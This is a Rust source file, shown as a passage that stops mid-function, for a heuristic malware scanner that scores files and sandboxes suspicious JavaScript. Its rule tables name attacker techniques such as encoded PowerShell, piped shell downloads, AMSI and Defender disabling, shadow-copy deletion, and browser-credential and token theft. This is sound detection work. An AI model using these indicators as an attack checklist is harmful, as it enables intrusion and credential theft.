//! fangscan: fast heuristic malware triage. Rust walks and checks every file in parallel; suspicious
//! JavaScript is then run inside a Rhino sandbox on the JVM (jsbox/JsBox.java), so obfuscated payloads
//! reveal what they actually do instead of hiding behind eval and char codes.

mod archive;
mod cab;
mod contain;
mod decrypt;
mod disc;
mod disk;
#[cfg(test)]
mod fuzz;
mod json;
mod local;
mod office;
mod pdf;
mod ppmd;
mod program;
mod rar;
mod sevenzip;
mod shield;
mod unhide;
mod unrar;
mod worker;

use json::json_str;
use std::collections::BTreeSet;
use std::env;
use std::ffi::{OsStr, OsString};
use std::fs;
use std::io::{Read, Write};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, AtomicU64, AtomicUsize, Ordering::Relaxed};
use std::sync::{Condvar, Mutex, OnceLock};
use std::thread;
use std::time::{Duration, Instant};
use unhide::{Lang, is_program, unhide};

static INTERRUPTED: AtomicBool = AtomicBool::new(false);

#[cfg(windows)]
unsafe extern "system" {
    fn SetConsoleCtrlHandler(handler: Option<unsafe extern "system" fn(u32) -> i32>, add: i32) -> i32;
}

#[cfg(windows)]
unsafe extern "system" fn console_control(event: u32) -> i32 {
    // Not handled, so Windows ends fangscan: closing the window, or a second Ctrl+C while files in progress are finished.
    i32::from(matches!(event, 0 | 1) && !INTERRUPTED.swap(true, Relaxed))
}

fn install_interrupt_handler() {
    #[cfg(windows)]
    unsafe {
        let _ = SetConsoleCtrlHandler(Some(console_control), 1);
    }
}

/// (lowercase pattern, weight, meaning, MITRE ATT&CK technique or ""). Matched against script text and sandbox traces.
type Rule = (&'static str, u32, &'static str, &'static str);
const RULE_TABLE: &[Rule] = &[
    ("wscript.shell", 3, "runs shell commands (WScript.Shell)", "T1059"),
    ("shell.application", 3, "launches programs (Shell.Application)", "T1059"),
    ("adodb.stream", 3, "writes binary files (ADODB.Stream)", "T1105"),
    ("scripting.filesystemobject", 2, "file system access (FileSystemObject)", ""),
    // The Windows component, not the XMLHttpRequest every web page has.
    ("msxml2.xmlhttp", 2, "downloads over HTTP (XMLHTTP)", "T1105"),
    ("msxml2.serverxmlhttp", 2, "downloads over HTTP (XMLHTTP)", "T1105"),
    ("microsoft.xmlhttp", 2, "downloads over HTTP (XMLHTTP)", "T1105"),
    // The component or the library, not the proxy settings of the same name.
    ("winhttp.", 2, "downloads over HTTP (WinHttp)", "T1105"),
    ("winhttpopen", 2, "downloads over HTTP (WinHttp)", "T1105"),
    ("urldownloadtofile", 3, "downloads files", "T1105"),
    ("activexobject", 0, "creates COM objects", "T1559.001"), // old browser fallbacks do too
    ("powershell", 2, "starts PowerShell", "T1059.001"),
    ("-encodedcommand", 3, "encoded PowerShell command", "T1027.010"),
    (" -enc ", 3, "encoded PowerShell command", "T1027.010"),
    ("frombase64string", 2, "decodes a base64 payload", "T1140"),
    ("net.webclient", 3, "PowerShell web download", "T1105"),
    ("invoke-webrequest", 2, "PowerShell web download", "T1105"),
    ("invoke-expression", 2, "runs a string as PowerShell code", "T1059.001"),
    ("iex(", 2, "runs a string as PowerShell code", "T1059.001"),
    ("iex (", 2, "runs a string as PowerShell code", "T1059.001"),
    ("| iex", 2, "runs a string as PowerShell code", "T1059.001"),
    ("start-bitstransfer", 2, "PowerShell web download", "T1197"),
    ("invoke-restmethod", 2, "PowerShell web download", "T1105"),
    // Worth showing, but installers do it too.
    ("-w hidden", 0, "runs in a hidden window", "T1564.003"),
    ("-windowstyle hidden", 0, "runs in a hidden window", "T1564.003"),
    ("amsiutils", 5, "switches off antivirus checks (AMSI)", "T1562.001"),
    ("amsiinitfailed", 5, "switches off antivirus checks (AMSI)", "T1562.001"),
    ("-exclusionpath", 3, "tells Defender to skip files", "T1562.001"),
    ("-disablerealtimemonitoring", 5, "switches off Defender", "T1562.001"),
    ("virtualalloc", 2, "puts code straight into memory", "T1055"),
    ("createremotethread", 2, "puts code straight into memory", "T1055"),
    ("[reflection.assembly]::load(", 3, "loads a program from memory", "T1620"),
    ("certutil", 3, "certutil (LOLBin used to download/decode)", "T1105"),
    ("bitsadmin", 3, "bitsadmin (LOLBin used to download)", "T1197"),
    ("mshta", 3, "mshta (LOLBin that runs HTA scripts)", "T1218.005"),
    ("regsvr32", 3, "regsvr32 (LOLBin that loads DLLs)", "T1218.010"),
    ("rundll32", 3, "rundll32 (LOLBin that loads DLLs)", "T1218.011"),
    ("currentversion\\run", 3, "persistence via registry Run key", "T1547.001"),
    ("schtasks", 2, "persistence via scheduled task", "T1053.005"),
    ("delete shadows", 5, "deletes shadow copies (ransomware)", "T1490"),
    ("child_process", 0, "loads Node's module for starting programs", ""),
    // The sandbox trace always spells a call this way, however the script got hold of it.
    // Every build tool starts programs, so this alone proves little: the other rules judge what it starts.
    ("child_process\").exec(", 2, STARTS, "T1059"),
    ("child_process\").execsync(", 2, STARTS, "T1059"),
    ("child_process\").execfile", 2, STARTS, "T1059"),
    ("child_process\").exec)(", 2, STARTS, "T1059"), // made into a promise first
    ("child_process\").spawn", 2, STARTS, "T1059"),
    ("child_process').exec", 2, STARTS, "T1059"),
    ("child_process').spawn", 2, STARTS, "T1059"),
    ("| sh'", 3, "pipes a download into a shell", "T1059.004"),
    ("| sh\"", 3, "pipes a download into a shell", "T1059.004"),
    ("| bash", 3, "pipes a download into a shell", "T1059.004"),
    ("local storage\\leveldb", 3, "reads browser/Discord token storage", "T1528"),
    ("login data", 2, "reads saved browser passwords", "T1555.003"),
    ("wallet.dat", 3, "reads a crypto wallet", "T1005"),
    ("clipboard.read", 1, "reads the clipboard", "T1115"),
    ("mediadevices.getusermedia", 1, "uses the camera or microphone", "T1125"),
    ("getdisplaymedia", 1, "records the screen", "T1113"),
    ("discord.com/api/webhooks", 2, "sends data to a Discord webhook", "T1567.004"),
    ("discordapp.com/api/webhooks", 2, "sends data to a Discord webhook", "T1567.004"),
    ("eval(", 1, "evaluates dynamic code", "T1027"),
    ("new function(", 1, "builds code from strings", "T1027"),
    ("string.fromcharcode", 1, "builds strings from char codes (obfuscation)", "T1027"),
    ("unescape(", 1, "decodes escaped strings (obfuscation)", "T1027"),
    ("@cc_on", 1, "hides code in JScript conditional comments", "T1027"),
    ("atob(", 1, "decodes base64 (obfuscation)", "T1140"),
    // Written by the JVM sandbox when the script reads machine details or stalls.
    ("env-probe:", 1, "checks whether it runs in a VM or sandbox", "T1497.001"),
    ("long-sleep:", 2, "sleeps to outlast sandbox timeouts", "T1497.003"),
    ("vboxservice", 2, ANTI_VM, "T1497.001"),
    ("vboxtray", 2, ANTI_VM, "T1497.001"),
    ("vmtoolsd", 2, ANTI_VM, "T1497.001"),
    ("virtualbox", 2, ANTI_VM, "T1497.001"),
    ("vmware", 2, ANTI_VM, "T1497.001"),
    ("qemu", 2, ANTI_VM, "T1497.001"),
    ("sbiedll", 2, ANTI_VM, "T1497.001"),
    ("wdagutilityaccount", 2, ANTI_VM, "T1497.001"),
    ("wireshark", 2, ANTI_VM, "T1497.001"),
    ("procmon", 2, ANTI_VM, "T1497.001"),
    ("x64dbg", 2, ANTI_VM, "T1497.001"),
    ("ollydbg", 2, ANTI_VM, "T1497.001"),
    ("navigator.webdriver", 2, ANTI_VM, "T1497.001"),
];
/// The rules are stored scrambled: in the open, every copy of fangscan would look like the malware it describes.
fn rules() -> &'static [Rule] {
    static SCRAMBLED: [u8; table_size(RULE_TABLE)] = scramble(RULE_TABLE);
    static RULES: OnceLock<Vec<Rule>> = OnceLock::new();
    RULES.get_or_init(|| unscramble(&SCRAMBLED))
}

/// Changes with every byte: a fixed key is a trick fangscan looks for itself.
const fn key(at: usize) -> u8 {
    (at as u8).wrapping_mul(0x9D) ^ (at >> 8) as u8 ^ 0xA5
}

/// Bytes the scrambled table takes: per rule its weight, and three texts that each end with a zero.
const fn table_size(table: &[Rule]) -> usize {
    let (mut size, mut i) = (0, 0);
    while i < table.len() {
        size += 4 + table[i].0.len() + table[i].2.len() + table[i].3.len();
        i += 1;
    }
    size
}

/// Runs while compiling, so the readable table never reaches the program.
const fn scramble<const N: usize>(table: &[Rule]) -> [u8; N] {
    let mut out = [0; N];
    let mut zero = 0;
    while zero < N {
        out[zero] = key(zero);
        zero += 1;
    }
    let (mut at, mut i) = (0, 0);
    while i < table.len() {
        out[at] = table[i].1 as u8 ^ key(at);
        at += 1;
        let texts = [table[i].0.as_bytes(), table[i].2.as_bytes(), table[i].3.as_bytes()];
        let mut t = 0;
        while t < 3 {
            let mut c = 0;
            while c < texts[t].len() {
                out[at] = texts[t][c] ^ key(at);
                at += 1;
                c += 1;
            }
            at += 1;
            t += 1;
        }
        i += 1;
    }
    out
}

fn unscramble(table: &[u8]) -> Vec<Rule> {
    let plain: &'static [u8] = table.iter().enumerate().map(|(at, b)| b ^ key(at)).collect::<Vec<u8>>().leak();
    let (mut rules, mut rest) = (Vec::new(), plain);
    while let Some((&weight, texts)) = rest.split_first() {
        let mut parts = texts.splitn(4, |&b| b == 0);
        let mut text = || std::str::from_utf8(parts.next().unwrap()).unwrap();
        rules.push((text(), weight.into(), text(), text()));
        rest = parts.next().unwrap();
    }
    rules
}

/// The ATT&CK techniques fangscan recognises, and the plain-English step of an attack each one is ("" = none).
const TECHNIQUES: &[(&str, &str, &str)] = &[
    ("T1036.002", "Masquerading: Right-to-Left Override", "disguises itself"),
    ("T1036.007", "Masquerading: Double File Extension", "disguises itself"),
    ("T1036.008", "Masquerading: Masquerade File Type", "disguises itself"),
    ("T1027", "Obfuscated Files or Information", "hides its code"),
    ("T1027.010", "Obfuscated Files or Information: Command Obfuscation", "hides its code"),
    ("T1027.001", "Obfuscated Files or Information: Binary Padding", "hides its code"),
    ("T1027.002", "Obfuscated Files or Information: Software Packing", "hides its code"),
    ("T1059.005", "Command and Scripting Interpreter: Visual Basic", "runs commands"),
    ("T1221", "Template Injection", "downloads files"),
    ("T1559.002", "Inter-Process Communication: Dynamic Data Exchange", "runs commands"),
    ("T1204.002", "User Execution: Malicious File", "runs commands"),
    ("T1203", "Exploitation for Client Execution", "runs commands"),
    ("T1187", "Forced Authentication", "steals passwords"),
    ("T1003", "OS Credential Dumping", "steals passwords"),
    ("T1553.002", "Subvert Trust Controls: Code Signing", "fakes a signature"),
    ("T1056.001", "Input Capture: Keylogging", "records typing"),
    ("T1567", "Exfiltration Over Web Service", "sends data out"),
    ("T1486", "Data Encrypted for Impact", "encrypts files"),
    ("T1496", "Resource Hijacking", "mines cryptocurrency"),
    ("T1027.009", "Obfuscated Files or Information: Embedded Payloads", "hides its code"),
    ("T1027.013", "Obfuscated Files or Information: Encrypted/Encoded File", "hides its code"),
    ("T1140", "Deobfuscate/Decode Files or Information", "hides its code"),
    ("T1564.003", "Hide Artifacts: Hidden Window", "hides from view"),
    ("T1562.001", "Impair Defenses: Disable or Modify Tools", "switches off protection"),
    ("T1055", "Process Injection", "runs from memory"),
    ("T1620", "Reflective Code Loading", "runs from memory"),
    ("T1497", "Virtualization/Sandbox Evasion", "checks for a sandbox"),
    ("T1497.001", "Virtualization/Sandbox Evasion: System Checks", "checks for a sandbox"),
    ("T1497.003", "Virtualization/Sandbox Evasion: Time Based Evasion", "waits out the sandbox"),
    ("T1105", "Ingress Tool Transfer", "downloads files"),
    ("T1197", "BITS Jobs", "downloads files"),
    ("T1559.001", "Inter-Process Communication: Component Object Model", ""),
    ("T1059", "Command and Scripting Interpreter", "runs commands"),
    ("T1059.001", "Command and Scripting Interpreter: PowerShell", "runs commands"),
    ("T1059.004", "Command and Scripting Interpreter: Unix Shell", "runs commands"),
    ("T1218.005", "System Binary Proxy Execution: Mshta", "runs commands"),
    ("T1218.010", "System Binary Proxy Execution: Regsvr32", "runs commands"),
    ("T1218.011", "System Binary Proxy Execution: Rundll32", "runs commands"),
    ("T1547.001", "Boot or Logon Autostart Execution: Registry Run Keys / Startup Folder", "survives restarts"),
    ("T1053.005", "Scheduled Task/Job: Scheduled Task", "survives restarts"),
    ("T1555.003", "Credentials from Password Stores: Credentials from Web Browsers", "steals passwords"),
    ("T1528", "Steal Application Access Token", "steals passwords"),
    ("T1005", "Data from Local System", "steals files"),
    ("T1567.004", "Exfiltration Over Web Service: Exfiltration Over Webhook", "sends data out"),
    ("T1041", "Exfiltration Over C2 Channel", "sends data out"),
    ("T1115", "Clipboard Data", "spies on you"),
    ("T1125", "Video Capture", "spies on you"),
    ("T1113", "Screen Capture", "spies on you"),
    ("T1490", "Inhibit System Recovery", "destroys backups"),
];
/// Sandbox giveaways JsBox can switch on one at a time, and what to call them in a report.
const TRAITS: &[(&str, &str)] = &[
    ("model", "VM hardware model (VirtualBox)"),
    ("cpu", "a single CPU core"),
    ("memory", "only 2 GB of memory"),
    ("names", "a sandbox-style user, computer or file name"),
    ("uptime", "a computer that started minutes ago"),
    ("automation", "a browser driven by a robot"),
    ("clock", "a sleep that ends early"),
    ("disk", "a small disk"),
    ("screen", "a small screen"),
    ("tools", "VM or analysis programs running"),
    ("user", "nobody moving the mouse"),
];
const STARTS: &str = "starts programs (Node child_process)";
const ANTI_VM: &str = "looks for VMs, sandboxes or analysis tools";
const EVASIVE: &str = "[sandbox] evasive: only acts when it thinks it is on a real PC";
const ESCAPE: &str = "[sandbox] got past the script engine's lockdown; Java's SecurityManager stopped it";
const SCRIPT_EXTS: &[&str] = &["js", "mjs", "cjs", "jse", "vbs", "vbe", "wsf", "hta", "ps1", "psm1", "bat", "cmd", "html", "htm", "svg"];
const JS_EXTS: &[&str] = &["js", "mjs", "cjs"];
/// Windows programs, checked by program.rs.
const PROGRAM_EXTS: &[&str] = &["exe", "dll", "scr", "com", "pif", "cpl"];
/// Files whose hidden words unhide.rs can restore, by the language they are written in.
const POWERSHELL_EXTS: &[&str] = &["ps1", "psm1", "bat", "cmd"];
const VBSCRIPT_EXTS: &[&str] = &["vbs", "hta", "wsf"];
/// Web code, where minified bundles full of odd words are normal.
const WEB_EXTS: &[&str] = &["js", "mjs", "cjs", "html", "htm", "svg"];
/// JS that talks to Windows itself always goes to the sandbox: spelling every other word backwards won't dodge it.
/// Private data in the sandbox is its own name ("document.cookie"), so it can be recognised wherever a script sends it.
const SECRETS: &[&str] = &["document.cookie", "localstorage", "sessionstorage", "navigator.clipboard", "process.env", "readfilesync(", "readfile("];
const STEALS: &Rule = &("", 5, "sends your private data out", "T1041");
/// Calls that reach the network, as the sandbox trace spells them.
const NETWORK: &[&str] = &[
    "fetch(",
    "websocket(",
    "sendbeacon(",
    "eventsource(",
    "importscripts(",
    "xmlhttp",
    "winhttp",
    "new image(",
    "(\"img\").src",
    "(\"script\").src",
    "(\"iframe\").src",
    ".submit(",
    "require(\"http",
    "require(\"node:http",
    "require(\"net",
    "require(\"dns",
    "require(\"axios",
    "require(\"ws",
    "require(\"node-fetch",
    "require(\"request",
    "require(\"got",
    "require(\"undici",
];
/// What a script had its hands on, from the calls it made.
const TOUCHES: &[(&str, &str)] = &[
    ("document.cookie", "cookies"),
    ("localstorage", "saved website data"),
    ("sessionstorage", "saved website data"),
    ("indexeddb", "saved website data"),
    ("clipboard", "the clipboard"),
    ("mediadevices", "camera or microphone"),
    ("geolocation", "your location"),
    ("require(\"fs", "files"),
    ("require(\"node:fs", "files"),
    ("filesystemobject", "files"),
    ("adodb.stream", "files"),
    ("child_process", "other programs"),
    ("wscript.shell", "other programs"),
    ("shell.application", "other programs"),
    ("regread", "the registry"),
    ("regwrite", "the registry"),
    ("winmgmts", "system details"),
    ("require(\"os", "system details"),
    ("process.env", "environment variables"),
    ("innerhtml", "page content"),
    ("document.write", "page content"),
    ("createelement(", "page content"),
    ("navigator.useragent", "browser details"),
    ("navigator.plugins", "browser details"),
    ("screen.", "screen size"),
    ("getcontext(", "canvas drawing"),
    ("getparameter(", "graphics card details"),
    ("webassembly.", "WebAssembly"),
    ("serviceworker", "background service worker"),
    ("getbattery", "battery"),
];
const WINDOWS_API: &[&str] = &["activexobject", "wscript.", "getobject("];
/// Extensions people open without a second thought.
const LURE_EXTS: &[&str] =
    &["pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx", "txt", "rtf", "csv", "jpg", "jpeg", "png", "gif", "bmp", "mp3", "mp4", "avi", "mov", "wav"];
/// Documents that can carry macros, scripts or other files.
const DOCUMENT_EXTS: &[&str] = &[
    "pdf", "rtf", "doc", "docx", "docm", "dot", "dotx", "dotm", "xls", "xlsx", "xlsm", "xlsb", "xlt", "xltx", "xltm", "xla", "xlam", "ppt", "pptx", "pptm",
    "pps", "ppsx", "ppsm", "pot", "potx", "potm",
];
/// Extensions Windows runs on double-click.
const RUNNABLE_EXTS: &[&str] = &["exe", "scr", "com", "pif", "bat", "cmd", "js", "jse", "vbs", "vbe", "wsf", "hta", "ps1", "lnk", "msi", "jar"];
const MAX_READ: u64 = 16 << 20;
const HEADER: u64 = 4096;
/// Bigger modern scripts are app bundles, which would take minutes to rewrite.
const MAX_CONVERT: usize = 512 << 10;
/// A script that could have been written for one purpose, unlike an app.
const SMALL: usize = 64 << 10;
/// Rewriting takes seconds per script. In bigger scans, such as a whole drive, only scripts with a clear sign get it.
const THOROUGH: usize = 2000;
/// The files the user asked about by name.
static ASKED: OnceLock<Vec<PathBuf>> = OnceLock::new();
static BIG_SCAN: AtomicBool = AtomicBool::new(false);
/// In a parser worker: whether the person asked about the file being checked now (ASKED is for the scanner itself).
static ASKED_NOW: AtomicBool = AtomicBool::new(false);
/// What stands in for the triggers of an evasive script in a big scan.
const NOT_LOOKED_FOR: &str = "not looked for in a scan this big; scan the file alone to see";
const SANDBOX_TIMEOUT: Duration = Duration::from_secs(20);
/// A rewrite ends on its instruction budget in JsBox, the same on a busy PC; this only stops one slowed down far past it.
const CONVERT_TIMEOUT: Duration = Duration::from_secs(60);
const SUSPICIOUS: u32 = 3;
const MALWARE: u32 = 5;

#[derive(Default)]
struct Finding {
    path: PathBuf,
    /// Which file inside the ZIP at `path`: "bad.js", or "inner.zip > bad.js". Empty if it is the file itself.
    inside: String,
    score: u32,
    /// (weight, meaning, ATT&CK technique or "")
    reasons: Vec<(u32, String, &'static str)>,
    evidence: Vec<String>,
    /// What the script did on the "real PC", in order: (step, the trace line that shows it).
    chain: Vec<(&'static str, String)>,
    /// Sandbox giveaways that make the script play dead.
    triggers: Vec<&'static str>,
    /// Web addresses, defanged.
    indicators: Vec<String>,
    /// Network calls the script made in the sandbox, with what it sent.
    network: Vec<String>,
    touched: Vec<&'static str>,
    /// SHA-256 of the file itself (top-level files only), so it can be looked up on VirusTotal.
    hash: String,
    /// Why this file, or part of it, was not fully checked. Never empty-and-unflagged means clean: see `Status`.
    unchecked: Vec<String>,
}

impl Finding {
    fn add(&mut self, weight: u32, why: &str, technique: &'static str) {
        self.reasons.push((weight, why.into(), technique));
        self.score += weight;
    }

    fn merge(&mut self, other: Finding) {
        for (weight, why, technique) in other.reasons {
            if !self.reasons.iter().any(|r| r.1 == why) {
                self.add(weight, &why, technique);
            }
        }
        for why in other.unchecked {
            if !self.unchecked.contains(&why) {
                self.unchecked.push(why);
            }
        }
        for (all, more) in [(&mut self.evidence, other.evidence), (&mut self.indicators, other.indicators)] {
            for line in more {
                if all.len() < 10 && !all.contains(&line) {
                    all.push(line);
                }
            }
        }
    }

    /// Where it is. Windows names can't contain ">", so this is never mistaken for a plain path.
    fn place(&self) -> String {
        let path = self.path.display();
        if self.inside.is_empty() { path.to_string() } else { format!("{path} > {}", self.inside) }
    }

    fn techniques(&self) -> Vec<&'static str> {
        let mut ids: Vec<_> = self.reasons.iter().map(|r| r.2).filter(|t| !t.is_empty()).collect();
        ids.sort_unstable();
        ids.dedup();
        ids
    }
}

fn usage() -> ! {
    eprintln!(
        "usage: fangscan [--html report.html] <file-or-folder>...\n       fangscan --quarantine <file>... | --allow <file>... | --restore <id>... | --list-quarantine\nexit code: 0 everything checked, nothing flagged; 1 something flagged; 2 error; 3 nothing flagged, but not everything could be checked"
    );
    std::process::exit(2);
}

/// The commands that act on files instead of scanning them. Prints one line per file, and returns whether all went well.
fn manage(command: &str, items: &[OsString]) -> bool {
    let Some(home) = local::folder() else { return false };
    if command == "--list-quarantine" {
        for (id, path) in local::quarantined(&home) {
            println!("{id}  {path}");
        }
        return true;
    }
    let mut ok = !items.is_empty();
    for item in items {
        let done = match command {
            "--quarantine" => local::quarantine(&home, Path::new(item)),
            "--allow" => local::allow(&home, Path::new(item)),
            _ => local::restore(&home, &item.to_string_lossy()),
        };
        match done {
            Ok(line) => println!("{line}"),
            Err(e) => {
                println!("failed {}: {e}", item.to_string_lossy());
                ok = false;
            }
        }
    }
    ok
}

fn main() {
    let all: Vec<OsString> = env::args_os().skip(1).collect();
    if all.first().is_some_and(|a| a == "--about") {
        println!(r#"{{"malware":{MALWARE},"evasive":{},"techniques":{{{}}}}}"#, json_str(EVASIVE), techniques_json());
        return;
    }
    if all.first().is_some_and(|a| a == "--worker") {
        return worker::serve(); // started by the scanner itself, for archives and documents
    }
    if all.first().is_some_and(|a| a == "--shield") {
        return shield::serve(); // started by the add-on that Windows loads into PowerShell
    }
    if let Some(command) = all.first().and_then(|a| a.to_str()).filter(|a| ["--quarantine", "--allow", "--restore", "--list-quarantine"].contains(a)) {
        std::process::exit(if manage(command, &all[1..]) { 0 } else { 2 });
    }
    let mut roots = Vec::new();
    let mut html = None;
    let mut live = false;
    let mut args = env::args_os().skip(1);
    while let Some(arg) = args.next() {
        if arg == "--html" {
            html = Some(PathBuf::from(args.next().unwrap_or_else(|| usage())));
        } else if arg == "--live" {
            live = true; // for the app: progress and findings as they come, one per line
        } else {
            roots.push(PathBuf::from(arg));
        }
    }
    if roots.is_empty() {
        usage();
    }
    // Discovery failures are recorded as incomplete inspection, including when every root is missing.
    let mut traversal_issues = Vec::new();
    let _ = ASKED.set(if env::var_os("FANGSCAN_NEW").is_some() { Vec::new() } else { roots.clone() });
    install_interrupt_handler();
    let start = Instant::now();
    let mut files = Vec::new();
    for root in &roots {
        walk(root, &mut files, &mut traversal_issues);
    }
    if live {
        traversal_issues.iter().for_each(|(at, why)| println!("?{at}|{}", issue_message(why)));
    }
    clean_up();
    BIG_SCAN.store(files.len() > THOROUGH, Relaxed);
    let sandbox = sandbox().is_some();
    if !sandbox {
        eprintln!("warning: JS sandbox not available (Java is missing, or it was not built from the current source), JavaScript gets static checks only");
    }

    let next = AtomicUsize::new(0);
    let bytes = AtomicU64::new(0);
    let found = Mutex::new(Vec::new());
    // Files, or parts of them, that could not be fully checked: (where, why). Reported, never counted as clean.
    let unchecked: Mutex<Vec<(String, String)>> = Mutex::new(traversal_issues);
    let workers = thread::available_parallelism().map_or(4, |n| n.get());
    let completed: Vec<AtomicBool> = (0..files.len()).map(|_| AtomicBool::new(false)).collect();
    // A parser that panics is reported as "could not check" for that one file; the default hook would print to the
    // console the app reads, so it only writes to stderr.
    std::panic::set_hook(Box::new(|info| eprintln!("internal error: {info}")));
    thread::scope(|s| {
        for _ in 0..workers {
            s.spawn(|| {
                // Archives and documents, where the riskiest parsers are, are checked in a process of their own.
                let mut parser = None;
                while !INTERRUPTED.load(Relaxed) {
                    let index = next.fetch_add(1, Relaxed);
                    let Some(path) = files.get(index) else { break };
                    if live {
                        // `next` runs past the end by one per worker.
                        println!(
                            "@{}/{} {}",
                            next.load(Relaxed).min(files.len()),
                            files.len(),
                            json_str(&path.file_name().unwrap_or_default().to_string_lossy())
                        );
                    }
                    let name = path.to_string_lossy();
                    let uses_worker = is_archive(&name) || is_document(&name);
                    let mut hits =
                        if uses_worker { worker::check(&mut parser, path, sandbox, first_part(path), &bytes) } else { check(path, sandbox, false, &bytes) };
                    let mut notes: Vec<(String, String)> = hits
                        .iter()
                        .flat_map(|f| {
                            f.unchecked.iter().map(|why| {
                                let at = if why == worker::UNVERIFIED { path.display().to_string() } else { f.place() };
                                (at, why.clone())
                            })
                        })
                        .collect();
                    notes.sort();
                    notes.dedup();
                    if live {
                        // Archive member names and worker messages must stay on one physical line.
                        notes.iter().for_each(|(at, why)| println!("{}", live_issue(at, why)));
                    }
                    lock(&unchecked).extend(notes);
                    hits.retain(|f| f.score >= SUSPICIOUS);
                    // The list of known malware is stronger than the list of allowed files.
                    if !hits.is_empty() && !hits.iter().any(|f| f.reasons.iter().any(|r| r.1 == KNOWN)) && local::lists().allows(&hits[0].path) {
                        hits.clear();
                    }
                    // The hash lets the person look the file up on VirusTotal. Only the file itself, not what is inside it,
                    // and not huge files, where reading it all would cost more than it is worth.
                    if hits.iter().any(|f| f.inside.is_empty()) {
                        if let Some(hex) = fs::metadata(path)
                            .ok()
                            .filter(|m| m.len() <= 64 << 20)
                            .and_then(|_| fs::read(path).ok())
                            .and_then(|b| decrypt::sha256(&b))
                            .map(|h| local::hex(&h))
                        {
                            hits.iter_mut().filter(|f| f.inside.is_empty()).for_each(|f| f.hash = hex.clone());
                        }
                    }
                    if live {
                        // Path, score and details, split by characters no Windows path can contain.
                        // The desktop requires a manual decision for worker observations.
                        let prefix = if uses_worker { '~' } else { '!' };
                        hits.iter().for_each(|f| println!("{prefix}{}|{}|{}", f.path.display(), f.score, finding_json(f)));
                    }
                    lock(&found).extend(hits);
                    completed[index].store(true, Relaxed);
                }
            });
        }
    });

    let mut found = found.into_inner().unwrap_or_else(|e| e.into_inner());
    let mut unchecked = unchecked.into_inner().unwrap_or_else(|e| e.into_inner());
    unchecked.extend(interrupted_items(&files, &completed));
    unchecked.sort();
    unchecked.dedup();
    found.sort_by(|a, b| b.score.cmp(&a.score));
    let completeness = completeness_counts(&files, &unchecked);
    for f in found.iter().filter(|_| !live) {
        let verdict = if f.score >= MALWARE { "LIKELY MALWARE" } else { "SUSPICIOUS" };
        println!("\n{verdict}  score {}  {}", f.score, f.place());
        for (weight, why, _) in &f.reasons {
            println!("    +{weight} {why}");
        }
        for line in &f.evidence {
            println!("      > {line}");
        }
        for (title, items) in [
            ("steps", f.chain.iter().map(|c| c.0).collect::<Vec<_>>().join(" > ")),
            ("plays dead on", f.triggers.join(", ")),
            ("ATT&CK", f.techniques().join(", ")),
            ("contacts", f.indicators.join(", ")),
            ("touched", f.touched.join(", ")),
        ] {
            if !items.is_empty() {
                println!("    {title}: {items}");
            }
        }
    }
    // Kinds of file fangscan has no checks for are listed apart, so they can't bury a file it should have checked.
    let (unsupported, failed): (Vec<_>, Vec<_>) = unchecked.iter().partition(|(_, why)| issue_status(why) == InspectionStatus::Unsupported);
    for (title, items, shown) in [("NOT FULLY CHECKED", &failed, 200), ("NO CHECKS FOR THIS KIND OF FILE", &unsupported, 20)] {
        if !live && !items.is_empty() {
            println!("\n{title} ({}): these are not known to be clean", items.len());
            items.iter().take(shown).for_each(|(at, why)| println!("    {at}\n      - {}", issue_message(why)));
            if items.len() > shown {
                println!("    and {} more", items.len() - shown);
            }
        }
    }
    let malware = found.iter().filter(|f| f.score >= MALWARE).count();
    let (bytes, elapsed) = (bytes.load(Relaxed), start.elapsed());
    println!(
        "\n{} files discovered, {:.1} MB in {:.2?}: {} likely malware, {} suspicious, {} not fully checked",
        files.len(),
        bytes as f64 / 1e6,
        elapsed,
        malware,
        found.len() - malware,
        failed.iter().map(|u| &u.0).collect::<BTreeSet<_>>().len(),
    );
    println!(
        "Inspection: {} fully scanned files; {} partial, {} not scanned, {} unsupported, {} failed inspection items",
        completeness.fully_scanned_files, completeness.partially_scanned, completeness.not_scanned, completeness.unsupported, completeness.failed,
    );
    if SANDBOX_RUNS.load(Relaxed) > 0 {
        println!("JavaScript sandbox: {} runs, at most {} MB of memory in one", SANDBOX_RUNS.load(Relaxed), SANDBOX_PEAK.load(Relaxed) >> 20);
    }
    if let Some(out) = html {
        if let Err(e) = fs::write(&out, dashboard(&roots, &files, bytes, elapsed, &found, &unchecked)) {
            eprintln!("can't write {}: {e}", out.display());
            std::process::exit(2);
        }
        println!("dashboard: {}", out.display());
    }
    let _ = std::io::stdout().flush();
    std::process::exit(exit_code(!found.is_empty(), !unchecked.is_empty()));
}

/// Exit codes, as virus scanners use them: 0 everything checked and nothing flagged, 1 something flagged, 2 error,
/// 3 nothing flagged but some files could not be fully checked (so "clean" can't be said).
fn exit_code(flagged: bool, unchecked: bool) -> i32 {
    match (flagged, unchecked) {
        (true, _) => 1,
        (false, true) => 3,
        (false, false) => 0,
    }
}

/// A lock that a panic elsewhere can't turn into a second panic: the data behind it is plain lists, still usable.
fn lock<T>(m: &Mutex<T>) -> std::sync::MutexGuard<'_, T> {
    m.lock().unwrap_or_else(|e| e.into_inner())
}

fn techniques_json() -> String {
    TECHNIQUES.iter().map(|(id, name, _)| format!("{}:{}", json_str(id), json_str(name))).collect::<Vec<_>>().join(",")
}

fn finding_json(f: &Finding) -> String {
    let list = |items: Vec<String>| format!("[{}]", items.join(","));
    let status = if f.unchecked.is_empty() { InspectionStatus::FullyScanned.key() } else { issue_key(&f.unchecked[0]) };
    let statuses: BTreeSet<&str> = if f.unchecked.is_empty() {
        BTreeSet::from([InspectionStatus::FullyScanned.key()])
    } else {
        f.unchecked.iter().map(|reason| issue_key(reason)).collect()
    };
    format!(
        r#"{{"path":{},"inside":{},"score":{},"inspection_status":{},"inspection_statuses":{},"reasons":{},"evidence":{},"chain":{},"triggers":{},"techniques":{},"indicators":{},"network":{},"touched":{},"hash":{},"unchecked":{}}}"#,
        json_str(&f.path.display().to_string()),
        json_str(&f.inside),
        f.score,
        json_str(status),
        list(statuses.iter().map(|status| json_str(status)).collect()),
        list(f.reasons.iter().map(|(w, why, _)| format!("[{w},{}]", json_str(why))).collect()),
        list(f.evidence.iter().map(|e| json_str(e)).collect()),
        list(f.chain.iter().map(|(step, line)| format!("[{},{}]", json_str(step), json_str(line))).collect()),
        list(f.triggers.iter().map(|t| json_str(t)).collect()),
        list(f.techniques().iter().map(|t| json_str(t)).collect()),
        list(f.indicators.iter().map(|i| json_str(i)).collect()),
